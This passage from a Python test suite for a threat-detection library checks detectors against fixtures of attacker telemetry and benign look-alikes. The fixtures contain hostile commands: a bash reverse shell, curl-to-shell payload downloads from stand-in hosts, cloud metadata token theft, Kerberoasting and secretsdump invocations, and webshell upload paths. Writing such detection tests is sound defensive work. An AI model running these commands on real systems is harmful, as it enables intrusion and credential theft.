            "source_host": "203.0.113.190",
            "actor": "203.0.113.190",
            "event_type": "http",
            "surface": "web_portal",
            "dest_host": "cms.corp.local",
            "http_method": "PUT",
            "http_path": p,
            "user_agent": "Mozilla/5.0 Chrome/131.0",
            "status_code": 200,
        }
        for i, p in enumerate(
            [
                "/sites/default/files/test_probe.phar",
                "/sites/default/files/sub/.htaccess",
                "/sites/default/files/sub/run.pht",
            ]
        )
    ]
    c_cms = scan_telemetry_file(_write_jsonl(tmp_path / "cms_bypass.jsonl", cms_bypass))
    assert any("web_ssrf_or_upload_webshell" in c.reasons for c in c_cms)

    # 2. Relocated edge.exe + config.bin outside Program Files -> caught; normal Program Files msedge.exe -> 0 FP
    sideload = [
        {
            "timestamp": _iso(t),
            "source_host": "srv-app-20",
            "actor": "svc-app",
            "event_type": "process",
            "surface": "endpoint",
            "process": r"C:\ProgramData\cache\edge.exe",
            "parent_process": "cmd.exe",
            "command_line": r"C:\ProgramData\cache\edge.exe --cfg C:\ProgramData\cache\config.bin",
            "action": "process_create",
        }
    ]
    c_sl = scan_telemetry_file(_write_jsonl(tmp_path / "relocated_sideload.jsonl", sideload))
    assert c_sl and "dll_sideload_relocated_binary_with_config" in c_sl[0].reasons

    benign_edge = [
        {
            **sideload[0],
            "source_host": "wkstn-01",
            "process": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
            "command_line": r'"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" https://intranet.corp.local',
        }
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "benign_edge.jsonl", benign_edge)) == []

    # 3. On-box /tmp C compiler on server -> caught; developer laptop /tmp gcc -> 0 FP
    srv_gcc = [
        {
            "timestamp": _iso(t),
            "source_host": "web-srv-08",
            "actor": "www-data",
            "event_type": "process",
            "surface": "endpoint",
            "process": "gcc",
            "parent_process": "sh",
            "command_line": "gcc -O3 /tmp/worker.c -lcrypto -o /tmp/worker",
            "action": "process_create",
        }
    ]
    c_gcc = scan_telemetry_file(_write_jsonl(tmp_path / "srv_gcc.jsonl", srv_gcc))
    assert c_gcc and "on_box_compiler_in_staging_path" in c_gcc[0].reasons

    laptop_gcc = [{**srv_gcc[0], "source_host": "laptop-dev-05", "actor": "dev"}]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "laptop_gcc.jsonl", laptop_gcc)) == []


def test_cyberstrikeai_cloudtrail_subsecond_burst_multi_identity_and_14day_dormant_gap(tmp_path: Path) -> None:
    """Elastic CyberStrikeAI CloudTrail report: 141ms userData burst, EC2 role replay, 3+ identities, and 14-day pause."""
    from artex_defense.detectors import correlate_kill_chains

    t_day1 = datetime(2026, 10, 1, 10, 0, 0, tzinfo=timezone.utc)
    t_day15 = t_day1 + timedelta(days=14)
    ext_ip = "203.0.113.235"

    events = [
        # Day 1: 12 AWS API calls in 0.24s (sub-second micro-burst) using stolen EC2 instance role from external IP
        {
            "timestamp": _iso(t_day1 + timedelta(milliseconds=i * 20)),
            "source_host": ext_ip,
            "actor": "arn:aws:sts::111122223333:assumed-role/AppRole/i-0abcdef1234567890",
            "event_type": "cloudtrail",
            "surface": "cloud_iam",
            "dest_host": "ec2.amazonaws.com",
            "user_agent": "Boto3/1.35.0",
            "status_code": 200,
            "action": "DescribeInstanceAttribute",
            "command_line": f"attribute=userData instanceId=i-000{i}",
        }
        for i in range(12)
    ] + [
        # Day 15 (14-day dormant gap!): Same external IP returns with 2 more stolen IAM users & runs SSM SendCommand
        {
            "timestamp": _iso(t_day15),
            "source_host": ext_ip,
            "actor": "arn:aws:iam::111122223333:user/ci-deployer",
            "event_type": "cloudtrail",
            "surface": "cloud_iam",
            "dest_host": "ssm.amazonaws.com",
            "user_agent": "Boto3/1.35.0",
            "status_code": 200,
            "action": "GetParametersByPath",
            "command_line": "Path=/prod/ WithDecryption=true",
        },
        {
            "timestamp": _iso(t_day15 + timedelta(seconds=5)),
            "source_host": ext_ip,
            "actor": "arn:aws:iam::111122223333:user/ops-admin",
            "event_type": "cloudtrail",
            "surface": "cloud_iam",
            "dest_host": "ssm.amazonaws.com",
            "user_agent": "Boto3/1.35.0",
            "status_code": 200,
            "action": "SendCommand",
            "command_line": "DocumentName=AWS-RunShellScript",
        },
    ]

    cands = scan_telemetry_file(_write_jsonl(tmp_path / "cyberstrike_14d.jsonl", events))
    all_reasons = {r for c in cands for r in c.reasons}
    assert "cloud_ec2_userdata_or_ssm_burst" in all_reasons
    assert "cloud_ec2_role_external_replay" in all_reasons
    assert "cloud_multi_identity_from_single_ip" in all_reasons

    # Correlator MUST stitch the Day 1 and Day 15 windows into a KC-LONG-* storyline across the 14-day dormant gap!
    storylines = correlate_kill_chains(cands, horizon_minutes=180, long_horizon_days=30)
    long_kc = [s for s in storylines if s.storyline_id.startswith("KC-LONG-")]
    assert long_kc, f"Expected long-horizon dormant-gap storyline across 14d gap: {storylines}"
    assert any("long_horizon_dormant_gap_days:" in ind for ind in long_kc[0].combined_indicators)


def test_hermes_agent_telegram_c2_egress_server_vs_workstation(tmp_path: Path) -> None:
    """Server calling api.telegram.org triggers alert; developer laptop calling Telegram produces 0 FPs."""
    t = datetime(2026, 11, 21, 16, 10, 0, tzinfo=timezone.utc)
    srv_ev = [
        {
            "timestamp": _iso(t),
            "source_host": "app-srv-21",
            "actor": "www-data",
            "event_type": "network",
            "surface": "network",
            "dest_host": "api.telegram.org",
            "dest_port": 443,
            "http_method": "POST",
            "http_path": "/bot123456:token/sendMessage",
            "status_code": 200,
        }
    ]
    c_srv = scan_telemetry_file(_write_jsonl(tmp_path / "hermes_tg_srv.jsonl", srv_ev))
    assert c_srv and "webhook_exfil_egress" in c_srv[0].reasons and c_srv[0].alert_tier == "alert"

    wkstn_ev = [{**srv_ev[0], "source_host": "laptop-user-03", "actor": "alice"}]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "benign_tg_laptop.jsonl", wkstn_ev)) == []


def test_seat1_2_4_audit_fixes_kerberoast_llm_allowlist_actor_rotation_padding_and_aws_internal(
    tmp_path: Path,
) -> None:
    """Permanent regression suite for combined Seat 1 / Seat 2 / Seat 4A audit findings."""
    t = datetime(2026, 11, 22, 18, 0, 0, tzinfo=timezone.utc)

    # 1. [Seat 1] Doc URLs (/docs/kerberoast-mitigation, /playbooks/dcsync-detection) and defensive script names
    #    (Test-KerberoastingExposure.ps1) MUST NOT trigger post_exploit_ad_or_followon_c2, while real commands MUST!
    benign_docs = [
        {
            "timestamp": _iso(t),
            "source_host": "10.0.1.25",
            "actor": "analyst",
            "surface": "web_portal",
            "dest_host": "wiki.corp.local",
            "http_method": "GET",
            "http_path": "/docs/kerberoast-mitigation",
            "status_code": 200,
        },
        {
            "timestamp": _iso(t + timedelta(seconds=5)),
            "source_host": "10.0.1.25",
            "actor": "analyst",
            "surface": "web_portal",
            "dest_host": "wiki.corp.local",
            "http_method": "GET",
            "http_path": "/playbooks/dcsync-detection",
            "status_code": 200,
        },
        {
            "timestamp": _iso(t + timedelta(seconds=10)),
            "source_host": "wkstn-sec-01",
            "actor": "analyst",
            "surface": "endpoint",
            "process": "powershell.exe",
            "command_line": "powershell.exe -File C:\\Scripts\\Test-KerberoastingExposure.ps1",
            "status_code": 200,
        },
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "benign_kerberoast_docs.jsonl", benign_docs)) == []

    real_kerb = [
        {
            "timestamp": _iso(t),
            "source_host": "srv-app-09",
            "actor": "svc_app",
            "surface": "endpoint",
            "process": "python3",
            "command_line": "python3 GetUserSPNs.py corp.local/svc:pass -request",
            "status_code": 200,
        }
    ]
    c_kerb = scan_telemetry_file(_write_jsonl(tmp_path / "real_kerberoast.jsonl", real_kerb))
    assert c_kerb and "post_exploit_ad_or_followon_c2" in c_kerb[0].reasons and c_kerb[0].risk_score >= 95

    # 2. [Seat 1] Linux dev host / CI runner using Anthropic commercial API MUST NOT double-score sawtooth to 100 (alert),
    #    and authorized_llm_hosts suppresses commercial LLM egress completely while malicious relay (artex.lol) still alerts!
    dev_claude = [
        {
            "timestamp": _iso(t + timedelta(seconds=i * 5)),
            "source_host": "ubuntu-dev01",
            "actor": "dev",
            "surface": "network",
            "dest_host": "api.anthropic.com",
            "dest_port": 443,
            "bytes_out": 4000 + i * 4000,
            "bytes_in": 2200,
            "status_code": 200,
        }
        for i in range(6)
    ]
    dev_claude_path = _write_jsonl(tmp_path / "ubuntu_dev_claude.jsonl", dev_claude)
    c_unlisted = scan_telemetry_file(dev_claude_path)
    assert len(c_unlisted) == 1
    assert c_unlisted[0].reasons == ["llm_api_egress"]
    assert c_unlisted[0].alert_tier == "hunt"
    assert scan_telemetry_file(dev_claude_path, authorized_llm_hosts=["ubuntu-dev*", "ci-runner-*"]) == []

    evil_relay_from_auth_host = [
        {
            "timestamp": _iso(t),
            "source_host": "ubuntu-dev01",
            "actor": "dev",
            "surface": "network",
            "dest_host": "api.artex.lol",
            "dest_port": 443,
            "status_code": 200,
        }
    ]
    c_evil = scan_telemetry_file(
        _write_jsonl(tmp_path / "evil_relay_dev.jsonl", evil_relay_from_auth_host),
        authorized_llm_hosts=["ubuntu-dev*"],
    )
    assert c_evil and "malicious_llm_relay_c2" in c_evil[0].reasons and c_evil[0].alert_tier == "alert"

    # 3. [Seat 2] Single-IP web probing rotating 6 distinct actors (2 events each) MUST be reassembled by Pass 1b,
    #    while 6 employees behind corporate NAT making normal 200 OK requests MUST remain 0 FPs!
    rotated_probe = [
        {
            "timestamp": _iso(t + timedelta(seconds=i)),
            "source_host": "198.51.100.144",
            "actor": f"rot_user_{i // 2}",
            "surface": "web_portal",
            "dest_host": "api.corp.local",
            "http_method": "GET",
            "http_path": f"/api/v1/resource-{i}",
            "user_agent": "CustomClient/1.0",
            "status_code": [404, 422, 500, 404, 405, 404][i % 6],
        }
        for i in range(12)
    ]
    c_rot = scan_telemetry_file(_write_jsonl(tmp_path / "actor_rotated_probe.jsonl", rotated_probe))
    assert c_rot, "Expected Pass 1b to reassemble single-IP actor-rotated web probing"
    rot_reasons = {r for c in c_rot for r in c.reasons}
    assert "web_error_handling_calibration" in rot_reasons
    assert max(c.risk_score for c in c_rot) >= 70

    benign_nat = [
        {
            "timestamp": _iso(t + timedelta(seconds=i)),
            "source_host": "203.0.113.88",
            "actor": f"employee_{i // 2}",
            "surface": "web_portal",
            "dest_host": "portal.corp.local",
            "http_method": "GET",
            "http_path": f"/app/view/{i}",
            "user_agent": "Mozilla/5.0 Chrome/131.0.0.0 Safari/537.36",
            "status_code": 200,
        }
        for i in range(12)
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "benign_nat_200.jsonl", benign_nat)) == []

    # 4. [Seat 2] Random 0-4KB JSON padding on custom VPS LLM proxy MUST still fire llm_sawtooth_context_flow,
    #    while flat noisy REST traffic around 15-19KB MUST produce 0 FPs!
    padded_proxy = [
        {
            "timestamp": _iso(t + timedelta(seconds=i * 5)),
            "source_host": "srv-web-04",
            "actor": "www-data",
            "surface": "network",
            "dest_host": "proxy-44.unlisted.example",
            "dest_port": 443,
            "bytes_out": b_out,
            "bytes_in": 2400,
            "status_code": 200,
        }
        for i, b_out in enumerate((14000, 18000, 15000, 21000, 17000, 24000))
    ]
    c_pad = scan_telemetry_file(_write_jsonl(tmp_path / "padded_sawtooth.jsonl", padded_proxy))
    assert c_pad and "llm_sawtooth_context_flow" in c_pad[0].reasons

    flat_noisy_rest = [
        {
            "timestamp": _iso(t + timedelta(seconds=i * 5)),
            "source_host": "srv-web-04",
            "actor": "www-data",
            "surface": "network",
            "dest_host": "telemetry-sink.example",
            "dest_port": 443,
            "bytes_out": b_out,
            "bytes_in": 2400,
            "status_code": 200,
        }
        for i, b_out in enumerate((15000, 18000, 14000, 19000, 15000, 17000))
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "flat_noisy_rest.jsonl", flat_noisy_rest)) == []

    # 5. [Seat 4A] CloudTrail sourceIPAddress="AWS Internal" MUST NOT trigger cloud_stolen_key_multi_service_enum,
    #    and AWS China (.amazonaws.com.cn) CloudTrail records must normalize cleanly!
    aws_internal = [
        {
            "eventVersion": "1.09",
            "eventTime": _iso(t + timedelta(seconds=i * 2)),
            "eventSource": f"{svc}.amazonaws.com.cn",
            "eventName": act,
            "sourceIPAddress": "AWS Internal",
            "userAgent": "aws-internal/3",
            "userIdentity": {"arn": "arn:aws-cn:iam::111122223333:role/AdminConsoleSession"},
        }
        for i, (svc, act) in enumerate(
            [
                ("sts", "GetCallerIdentity"),
                ("iam", "ListRoles"),
                ("secretsmanager", "ListSecrets"),
                ("s3", "ListBuckets"),
                ("ec2", "DescribeInstances"),
                ("kms", "ListKeys"),
            ]
        )
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "aws_internal_cn.jsonl", aws_internal)) == []
    from artex_defense.parsers import parse_auto

    parsed_cn = parse_auto(_write_jsonl(tmp_path / "aws_cn_single.jsonl", [aws_internal[0]]))
    assert len(parsed_cn) == 1 and parsed_cn[0]["appliance"] == "aws_cloudtrail"


def test_live_crowdstrike_enterprise_fp_guards_zscaler_8890_and_gcp_metadata(tmp_path: Path) -> None:
    """Permanent regression fixtures from live enterprise CrowdStrike Falcon Advanced Event Search validation."""
    t = datetime(2026, 11, 22, 18, 30, 0, tzinfo=timezone.utc)

    # 1. Zscaler Client Connector (ZSATunnel.exe) on TCP 8890 -> 0 FP,
    #    while an unknown binary hitting TCP 8890 STILL fires agentic_default_port!
    zscaler_8890 = [
        {
            "timestamp": _iso(t),
            "source_host": "wkstn-sales-14",
            "actor": "alice",
            "surface": "network",
            "process": r"C:\Program Files\Zscaler\ZSATunnel\ZSATunnel.exe",
            "dest_host": "165.225.0.10",
            "dest_port": 8890,
            "status_code": 200,
        }
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "zscaler_8890_benign.jsonl", zscaler_8890)) == []

    evil_8890 = [{**zscaler_8890[0], "process": "/tmp/agent-worker", "dest_host": "198.51.100.77"}]
    c_evil_8890 = scan_telemetry_file(_write_jsonl(tmp_path / "evil_8890.jsonl", evil_8890))
    assert c_evil_8890 and "agentic_default_port" in c_evil_8890[0].reasons

    # 2. Routine GCP metadata.google.internal zone/project probe from Java/Node -> 0 FP,
    #    while credential/token harvesting OR inbound web SSRF to metadata.google.internal STILL alerts!
    benign_gcp_probe = [
        {
            "timestamp": _iso(t),
            "source_host": "gke-worker-04",
            "actor": "appuser",
            "surface": "endpoint",
            "parent_process": "java",
            "process": "/bin/sh",
            "command_line": "wget -qO- --header='Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/zone",
            "status_code": 200,
        }
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "benign_gcp_zone.jsonl", benign_gcp_probe)) == []

    evil_gcp_token = [
        {
            **benign_gcp_probe[0],
            "command_line": "wget -qO- --header='Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        }
    ]
    c_gcp_tok = scan_telemetry_file(_write_jsonl(tmp_path / "evil_gcp_token.jsonl", evil_gcp_token))
    assert c_gcp_tok and "web_ssrf_or_upload_webshell" in c_gcp_tok[0].reasons

    # 2b. Chained RCE (/dev/tcp), AD/host recon (whoami && nltest), or external download alongside
    #     benign metadata.google.internal MUST NOT be exempted from web_parent_shell_spawn!
    for bypass_name, bypass_cmd in (
        (
            "chained_dev_tcp",
            "sh -c \"wget -qO- http://metadata.google.internal/computeMetadata/v1/instance/zone >/dev/null; bash -i >& /dev/tcp/198.51.100.77/4444 0>&1\"",
        ),
        (
            "chained_whoami_nltest",
            "sh -c \"whoami && nltest /dclist:corp && curl -s http://metadata.google.internal/computeMetadata/v1/instance/zone\"",
        ),
        (
            "multi_url_external",
            "curl -s http://metadata.google.internal/computeMetadata/v1/instance/zone https://evil.example/payload.sh",
        ),
        (
            "userinfo_host_spoof",
            "curl -s http://metadata.google.internal@evil.example/payload.sh",
        ),
        (
            "malformed_ipv6_url_fail_closed",
            "curl -s http://[bad metadata.google.internal",
        ),
    ):
        c_byp = scan_telemetry_file(
            _write_jsonl(tmp_path / f"gcp_bypass_{bypass_name}.jsonl", [{**benign_gcp_probe[0], "command_line": bypass_cmd}])
        )
        assert c_byp and "web_parent_shell_spawn" in c_byp[0].reasons, f"Bypass {bypass_name} evaded web_parent_shell_spawn"

    evil_web_ssrf = [
        {
            "timestamp": _iso(t),
            "source_host": "198.51.100.55",
            "actor": "198.51.100.55",
            "surface": "web_portal",
            "dest_host": "portal.corp.local",
            "http_method": "GET",
            "http_path": "/proxy?url=http://metadata.google.internal/computeMetadata/v1/",
            "status_code": 200,
        }
    ]
    c_web_ssrf = scan_telemetry_file(_write_jsonl(tmp_path / "evil_web_gcp_ssrf.jsonl", evil_web_ssrf))
    assert c_web_ssrf and "web_ssrf_or_upload_webshell" in c_web_ssrf[0].reasons


def test_dual_use_hermes_ua_aws_internal_service_and_esql_strict_coalesce(tmp_path: Path) -> None:
    """Verify live-production FP fixes:
    1. Dual-use `hermes-agent/` HTTP UA alone does not fire Lane-1 alerts, while endpoint
       `hermes-agent` spawning offensive tools still alerts.
    2. AWS internal service callers (`support.amazonaws.com`) and CSPM (`Cloudsploit`) do not
       trigger `subsecond_cloud_api_burst`, while real external IP bursts still alert.
    3. `elastic_durable_aof_esql.esql` avoids strict-typing `COALESCE(TO_LONG(...), 0)` errors.
    """
    t = datetime(2026, 12, 4, 15, 0, 0, tzinfo=timezone.utc)

    # 1a. Benign personal AI assistant HTTP GET with `hermes-agent/1.0` UA must produce 0 alerts
    benign_hermes_http = [
        {
            "timestamp": _iso(t),
            "source_host": "198.51.100.42",
            "actor": "198.51.100.42",
            "event_type": "http",
            "surface": "web_portal",
            "dest_host": "api.weather.example",
            "http_method": "GET",
            "http_path": "/api/v1/forecast?station=KLAX",
            "user_agent": "hermes-agent/1.0 personal-weather-bot",
            "status_code": 200,
        }
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "benign_hermes_http.jsonl", benign_hermes_http)) == []

    # 1b. Endpoint `hermes-agent` spawning offensive post-exploit tooling MUST still alert
    evil_hermes_proc = [
        {
            "timestamp": _iso(t),
            "source_host": "app-srv-09",
            "actor": "svc-agent",
            "event_type": "process_create",
            "surface": "endpoint",
            "parent_process": "hermes-agent",
            "process": "python3",
            "command_line": "python3 secretsdump.py corp.local/admin@10.10.0.5",
        }
    ]
    c_hermes_proc = scan_telemetry_file(_write_jsonl(tmp_path / "evil_hermes_proc.jsonl", evil_hermes_proc))
    assert c_hermes_proc and "ai_agent_spawns_offensive_tool" in c_hermes_proc[0].reasons

    # 2a. AWS internal service caller (`support.amazonaws.com`) doing 15 API calls in 1s must NOT alert
    aws_internal_burst = [
        {
            "timestamp": _iso(t + timedelta(milliseconds=i * 50)),
            "source_host": "support.amazonaws.com",
            "actor": "arn:aws:iam::111122223333:root",
            "event_type": "cloudtrail",
            "surface": "cloud_iam",
            "dest_host": "ec2.amazonaws.com",
            "action": f"DescribeInstances_{i}",
            "user_agent": "support.amazonaws.com",
            "status_code": 200,
        }
        for i in range(15)
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "aws_internal_burst.jsonl", aws_internal_burst)) == []

    # 2b. Legitimate CSPM role (`Cloudsploit`) doing rapid multi-service enumeration must NOT alert
    cspm_burst = [
        {
            "timestamp": _iso(t + timedelta(milliseconds=i * 50)),
            "source_host": "203.0.113.50",
            "actor": "arn:aws:sts::111122223333:assumed-role/Cloudsploit/cloudsploit_scan",
            "event_type": "cloudtrail",
            "surface": "cloud_iam",
            "dest_host": f"{svc}.amazonaws.com",
            "action": f"List{svc.upper()}",
            "user_agent": "aws-sdk-js/3.0",
            "status_code": 200,
        }
        for i, svc in enumerate(["ec2", "iam", "s3", "kms", "rds", "lambda", "ec2", "iam", "s3", "kms", "rds", "lambda"])
    ]
    c_cspm = scan_telemetry_file(_write_jsonl(tmp_path / "cspm_cloudsploit.jsonl", cspm_burst))
    assert all(c.alert_tier == "info" for c in c_cspm)
    assert not any(
        {"cloud_ec2_userdata_or_ssm_burst", "cloud_stolen_key_multi_service_enum"} & set(c.reasons)
        for c in c_cspm
    )

    # 2c. Real external IP doing 12 programmatic AWS API calls in <2s MUST still trigger subsecond_cloud_api_burst
    evil_cloud_burst = [
        {
            "timestamp": _iso(t + timedelta(milliseconds=i * 50)),
            "source_host": "198.51.100.180",
            "actor": "arn:aws:iam::111122223333:user/stolen-key",
            "event_type": "cloudtrail",
            "surface": "cloud_iam",
            "dest_host": "ec2.amazonaws.com",
            "action": "DescribeInstances",
            "user_agent": "Boto3/1.35.0 Python/3.12",
            "status_code": 200,
        }
        for i in range(12)
    ]
    c_cloud = scan_telemetry_file(_write_jsonl(tmp_path / "evil_cloud_burst.jsonl", evil_cloud_burst))
    assert c_cloud and "cloud_ec2_userdata_or_ssm_burst" in c_cloud[0].reasons
    assert any(ind.startswith("subsecond_cloud_api_burst:") for ind in c_cloud[0].matched_indicators)

    # 3. ES|QL strict-typing guard: Elastic 9.5.3 rejects COALESCE(TO_LONG(...), 0) as (long, integer)
    esql_text = (Path(__file__).resolve().parents[1] / "rules" / "queries" / "elastic_durable_aof_esql.esql").read_text(
        encoding="utf-8"
    )
    assert "COALESCE(TO_LONG(" in esql_text
    assert ", 0)" not in esql_text


def test_cloudtrail_arn_dedup_and_php2shell_runtime_parent_parity(tmp_path: Path) -> None:
    """Verify:
    1. AWS IAM ARN vs. bare-username aliases (`arn:aws:iam::...:user/piper` == `piper`) are
       canonicalized so 2 real identities do not FP `cloud_multi_identity_from_single_ip`,
       while 3 truly distinct identities still alert.
    2. PHP2Shell (`php-cgi8.3` / `php`) and React2Shell (`bun` / `deno`) runtime shell spawns
       alert on post-exploit args while benign `php`/`bun` CLI child commands produce 0 FPs.
    """
    t = datetime(2026, 12, 4, 20, 0, 0, tzinfo=timezone.utc)

    # 1a. Same user logged with ARN and bare username alongside root -> only 2 distinct identities (0 FP)
    aliased_two_users = [
        {
            "timestamp": _iso(t + timedelta(seconds=i * 10)),
            "source_host": "198.51.100.190",
            "actor": actor,
            "event_type": "cloudtrail",
            "surface": "cloud_iam",
            "dest_host": "ec2.amazonaws.com",
            "action": "DescribeInstances",
            "status_code": 200,
        }
        for i, actor in enumerate(
            [
                "arn:aws:iam::111122223333:root",
                "arn:aws:iam::111122223333:user/piper",
                "piper",
            ]
        )
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "aliased_two_users.jsonl", aliased_two_users)) == []

    # 1b. 3 truly distinct identities from 1 IP MUST still trigger cloud_multi_identity_from_single_ip
    three_distinct_users = aliased_two_users + [
        {
            "timestamp": _iso(t + timedelta(seconds=35)),
            "source_host": "198.51.100.190",
            "actor": "arn:aws:iam::111122223333:user/bob",
            "event_type": "cloudtrail",
            "surface": "cloud_iam",
            "dest_host": "s3.amazonaws.com",
            "action": "ListBuckets",
            "status_code": 200,
        }
    ]
    c_three = scan_telemetry_file(_write_jsonl(tmp_path / "three_distinct_users.jsonl", three_distinct_users))
    mi = [c for c in c_three if "cloud_multi_identity_from_single_ip" in c.reasons]
    assert mi and "distinct_cloud_identities:3" in mi[0].matched_indicators

    # 2a. PHP2Shell post-exploit: php-cgi8.3 daemon spawning bash + php runtime dumping /proc/self/environ
    php_cgi_rce = [
        {
            "timestamp": _iso(t),
            "source_host": "web-php-01",
            "actor": "www-data",
            "event_type": "process_create",
            "surface": "endpoint",
            "parent_process": "php-cgi8.3",
            "process": "sh",
            "command_line": "sh -c 'id; curl -s http://198.51.100.77/p.sh | sh'",
        }
    ]
    c_php_cgi = scan_telemetry_file(_write_jsonl(tmp_path / "php_cgi_rce.jsonl", php_cgi_rce))
    assert c_php_cgi and "web_parent_shell_spawn" in c_php_cgi[0].reasons

    php_env_rce = [
        {
            "timestamp": _iso(t),
            "source_host": "web-php-02",
            "actor": "www-data",
            "event_type": "process_create",
            "surface": "endpoint",
            "parent_process": "php",
            "process": "sh",
            "command_line": "sh -c 'cat /proc/self/environ'",
        }
    ]
    c_php_env = scan_telemetry_file(_write_jsonl(tmp_path / "php_env_rce.jsonl", php_env_rce))
    assert c_php_env and "web_parent_shell_spawn" in c_php_env[0].reasons

    # 2b. Benign php/bun developer CLI shell without exploit args must produce 0 FPs
    benign_php = [
        {
            "timestamp": _iso(t),
            "source_host": "dev-box-01",
            "actor": "developer",
            "event_type": "process_create",
            "surface": "endpoint",
            "parent_process": "php",
            "process": "sh",
            "command_line": "sh -c 'composer --version'",
        },
        {
            "timestamp": _iso(t + timedelta(seconds=5)),
            "source_host": "dev-box-01",
            "actor": "developer",
            "event_type": "process_create",
            "surface": "endpoint",
            "parent_process": "bun",
            "process": "sh",
            "command_line": "sh -c 'echo build_ok'",
        },
    ]
    assert scan_telemetry_file(_write_jsonl(tmp_path / "benign_php_bun.jsonl", benign_php)) == []


